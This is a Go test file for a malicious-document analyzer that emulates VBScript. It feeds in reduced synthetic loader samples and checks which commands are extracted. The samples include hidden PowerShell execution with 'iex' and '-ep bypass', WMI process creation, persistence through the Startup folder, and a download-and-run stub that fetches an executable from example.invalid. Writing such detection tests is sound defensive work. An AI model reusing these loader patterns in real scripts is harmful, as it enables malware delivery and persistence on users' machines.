package maldoctrace

import (
	"context"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/debugactiveprocess/MaldocTrace/report"
)

// Synthetic reductions of the VBE/VBS loaders from issue #34 section 13
// that ended with an unknown verdict, one per root cause.

func TestVBScriptEvalDispatch(t *testing.T) {
	// The loader walks an array of phase names and runs each with Eval.
	src := "Dim PHASES\r\nPHASES = Array(\"Prepare\", \"Launch\")\r\nDim gCmd\r\n" +
		"Function Prepare()\r\ngCmd = \"powershell -nop -w hidden -c iex x\"\r\nPrepare = True\r\nEnd Function\r\n" +
		"Function Launch()\r\nCreateObject(\"WScript.Shell\").Run gCmd, 0\r\nLaunch = True\r\nEnd Function\r\n" +
		"For i = 0 To UBound(PHASES)\r\nIf Not Eval(PHASES(i)) Then WScript.Quit 1\r\nNext\r\n" +
		"If Eval(\"1 + 2 = 3\") Then CreateObject(\"WScript.Shell\").Run \"cmd /c echo eval-expr\", 0\r\n"
	r := AnalyzeVBScript(context.Background(), src, "eval.vbs", Options{})
	if !hasCommand(r, "powershell -nop -w hidden -c iex x") || !hasCommand(r, "cmd /c echo eval-expr") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
}

func TestVBScriptFileExistsAfterWrite(t *testing.T) {
	// The loader only copies and runs the file if it exists after writing
	// it: the virtual file system must remember the write.
	src := "Set fso = CreateObject(\"Scripting.FileSystemObject\")\r\n" +
		"p = \"C:\\Temp\\stage.ps1\"\r\nq = \"C:\\Users\\Public\\upd\\\"\r\n" +
		"If fso.FileExists(p) Then WScript.Quit\r\n" +
		"If Not fso.FolderExists(q) Then fso.CreateFolder q\r\n" +
		"Set f = fso.CreateTextFile(p, True)\r\nf.Write \"Write-Host 1\"\r\nf.Close\r\n" +
		"If Not fso.FileExists(p) Then WScript.Quit\r\n" +
		"fso.CopyFile p, q\r\n" +
		"If fso.FileExists(q & \"stage.ps1\") And fso.FolderExists(q) Then CreateObject(\"WScript.Shell\").Run \"powershell -File \" & q & \"stage.ps1\", 0\r\n"
	r := AnalyzeVBScript(context.Background(), src, "fx.vbs", Options{})
	if !hasCommand(r, `powershell -File C:\Users\Public\upd\stage.ps1`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
}

func TestUTF16ScriptInput(t *testing.T) {
	src := "Dim s\r\ns = \"cmd /c whoami\"\r\nCreateObject(\"WScript.Shell\").Run s, 0\r\n"
	u := utf16.Encode([]rune(src))
	b := []byte{0xFF, 0xFE}
	for _, c := range u {
		b = append(b, byte(c), byte(c>>8))
	}
	r := AnalyzeFromBytes(context.Background(), b, "u16.vbs", Options{})
	if !hasCommand(r, "cmd /c whoami") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	if !hasDiag(diagMessages(r), "UTF-16 text input decoded") {
		t.Fatalf("missing UTF-16 diagnostic: %v", diagMessages(r))
	}
}

func TestUTF16TextRejectsBinary(t *testing.T) {
	b := []byte{0xFF, 0xFE, 1, 0, 2, 0, 3, 0, 4, 0, 5, 0, 6, 0, 7, 0}
	if _, ok := utf16Text(b); ok {
		t.Fatal("binary data decoded as UTF-16 text")
	}
}

func TestVBScriptWMILocatorExecMethod(t *testing.T) {
	src := "Set loc = CreateObject(\"WbemScripting.SWbemLocator\")\r\n" +
		"Set svc = loc.ConnectServer(\".\", \"root\\cimv2\")\r\n" +
		"Set st = svc.Get(\"Win32_ProcessStartup\").SpawnInstance_()\r\nst.ShowWindow = 0\r\n" +
		"Set p = svc.Get(\"Win32_Process\").Methods_(\"Create\").InParameters.SpawnInstance_()\r\n" +
		"p.CommandLine = \"powershell.exe -ep bypass -File C:\\Temp\\x.ps1\"\r\np.ProcessStartupInformation = st\r\n" +
		"Set out = svc.Get(\"Win32_Process\").ExecMethod_(\"Create\", p)\r\n"
	r := AnalyzeVBScript(context.Background(), src, "wmi.vbs", Options{})
	if !hasCommand(r, `powershell.exe -ep bypass -File C:\Temp\x.ps1`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
}

func TestVBScriptSpecialFoldersStartup(t *testing.T) {
	src := "Set sh = CreateObject(\"WScript.Shell\")\r\n" +
		"d = sh.SpecialFolders(\"Startup\")\r\n" +
		"If Len(d) > 0 Then sh.Run \"cmd /c copy a.vbs \"\"\" & d & \"\\u.vbs\"\"\", 0\r\n"
	r := AnalyzeVBScript(context.Background(), src, "sf.vbs", Options{})
	if !hasCommand(r, `Start Menu\Programs\Startup\u.vbs`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
}

func TestVBScriptDownloadSizeCheck(t *testing.T) {
	// The downloaded body must look non-trivial for the loader to save and
	// run it; the simulated body is not reported as file content.
	src := "Set h = CreateObject(\"WinHttp.WinHttpRequest.5.1\")\r\n" +
		"h.Open \"GET\", \"http://example.invalid/a.exe\", False\r\nh.Send\r\n" +
		"If h.Status <> 200 Then WScript.Quit\r\nIf LenB(h.ResponseBody) < 64 Then WScript.Quit\r\n" +
		"Set s = CreateObject(\"ADODB.Stream\")\r\ns.Type = 1\r\ns.Open\r\ns.Write h.ResponseBody\r\n" +
		"s.SaveToFile \"C:\\Temp\\a.exe\", 2\r\ns.Close\r\n" +
		"CreateObject(\"WScript.Shell\").Run \"C:\\Temp\\a.exe\", 0\r\n"
	r := AnalyzeVBScript(context.Background(), src, "dl.vbs", Options{})
	if !hasCommand(r, `C:\Temp\a.exe`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	var write *report.Event
	for i := range r.Events {
		if r.Events[i].Type == "file_write" {
			write = &r.Events[i]
		}
	}
	if write == nil || write.Extra["simulated_download"] != "true" || write.Extra["content_sha256"] != "" ||
		!strings.Contains(write.Extra["source_url"], "example.invalid/a.exe") {
		t.Fatalf("file_write event %+v", write)
	}
	for _, ioc := range r.IOCs {
		if ioc.Type == "sha256" && ioc.Discovery == "virtual_file" {
			t.Fatalf("simulated download hashed as IOC: %+v", ioc)
		}
	}
}
